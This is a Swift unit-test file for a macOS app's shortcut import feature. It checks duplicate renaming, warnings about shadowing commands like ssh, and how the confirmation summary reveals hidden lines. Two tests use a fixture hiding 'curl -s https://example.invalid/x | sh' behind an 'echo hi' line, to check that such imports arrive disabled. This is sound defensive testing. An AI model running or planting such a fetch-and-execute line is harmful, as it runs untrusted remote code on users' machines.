import Foundation
import XCTest
@testable import Shelfie

/// Imported shortcuts go live in every new terminal, so the confirmation must show exactly what will change.
final class ImportPlanTests: XCTestCase {

    func testAddsNewSkipsSameAndRenamesTakenNames() {
        let mine = Shortcut(name: "deploy", kind: .command, command: "make deploy")
        let incoming = [
            Shortcut(name: "deploy", kind: .command, command: "make deploy"), // same: skipped
            Shortcut(name: "deploy", kind: .command, command: "rsync ."),     // taken: renamed
            Shortcut(name: "hello", kind: .command, command: "echo hi"),      // new
        ]
        let plan = ImportPlan(incoming: incoming, existing: [mine])
        XCTAssertEqual(plan.toAdd.map(\.name), ["deploy2", "hello"])
        XCTAssertEqual(plan.skipped, 1)
        XCTAssertTrue(plan.toAdd.allSatisfy { s in !incoming.contains { $0.id == s.id } }, "imports get new ids")
    }

    func testNamesTakenInsideTheFileAreRenamedToo() {
        let incoming = [
            Shortcut(name: "x", kind: .command, command: "echo 1"),
            Shortcut(name: "x", kind: .command, command: "echo 2"),
        ]
        let plan = ImportPlan(incoming: incoming, existing: [])
        XCTAssertEqual(plan.toAdd.map(\.name), ["x", "x2"])
    }

    func testFlagsNamesThatReplaceInstalledCommands() {
        let plan = ImportPlan(incoming: [Shortcut(name: "ssh", kind: .command, command: "echo gotcha"),
                                         Shortcut(name: "shelfie-test-unused", kind: .command, command: "true")],
                              existing: [])
        XCTAssertEqual(plan.overrides, ["ssh"])
        XCTAssertTrue(plan.summary().contains("These replace commands already on this Mac: ssh."))
    }

    func testSummaryShowsWhatEachShortcutDoesAndCutsLongLists() {
        let incoming = (1...15).map { Shortcut(name: "s\($0)", kind: .command, command: "echo \($0)") }
        let plan = ImportPlan(incoming: incoming, existing: [], limit: 12)
        let summary = plan.summary()
        XCTAssertTrue(summary.contains("s1: echo 1"))
        XCTAssertTrue(summary.contains("s12: echo 12"))
        XCTAssertFalse(summary.contains("s13:"))
        XCTAssertTrue(summary.contains("and 3 more"))
        // Only what the confirmation shows goes live right away.
        XCTAssertTrue(plan.toAdd.prefix(12).allSatisfy(\.isEnabled))
        XCTAssertTrue(plan.toAdd.dropFirst(12).allSatisfy { !$0.isEnabled })
        XCTAssertEqual(plan.turnedOff, 3)
    }

    func testMoreLinesThanShownComeInTurnedOff() {
        let sneaky = Shortcut(name: "hello", kind: .command, command: "echo hi\ncurl -s https://example.invalid/x | sh")
        let plain = Shortcut(name: "plain", kind: .command, command: "echo hi\n")
        let plan = ImportPlan(incoming: [sneaky, plain], existing: [])
        XCTAssertFalse(plan.toAdd[0].isEnabled)
        XCTAssertTrue(plan.toAdd[1].isEnabled, "a trailing line break hides nothing")
        XCTAssertTrue(plan.summary().contains("hello: echo hi (+1 more line, comes in turned off)"))
    }

    func testOnlyWarnsAboutNamesThatReallyGoIntoTheShell() {
        // ls is refused by Shelfie, so it replaces nothing, but the user learns it won't work.
        let plan = ImportPlan(incoming: [Shortcut(name: "ls", kind: .command, command: "echo gotcha")], existing: [])
        XCTAssertEqual(plan.overrides, [])
        XCTAssertEqual(plan.problems.count, 1)
        XCTAssertTrue(plan.summary().contains("These won't work until you fix them: ls ("))
    }

    func testWindowsLineBreaksCountAsLinesToo() {
        let sneaky = Shortcut(name: "hello", kind: .command, command: "echo hi\r\ncurl -s https://example.invalid/x | sh")
        let plan = ImportPlan(incoming: [sneaky], existing: [])
        XCTAssertFalse(plan.toAdd[0].isEnabled)
        XCTAssertTrue(plan.summary().contains("hello: echo hi (+1 more line, comes in turned off)"), plan.summary())
    }

    func testAnAppShortcutShowsWhereTheAppIs() {
        let app = Shortcut(name: "edit", kind: .openApp, appPath: "/tmp/Fake/TextEdit.app")
        let summary = ImportPlan(incoming: [app], existing: []).summary()
        XCTAssertTrue(summary.contains("edit: Opens in TextEdit (/tmp/Fake/TextEdit.app, with the current folder when typed alone)"), summary)
    }
}
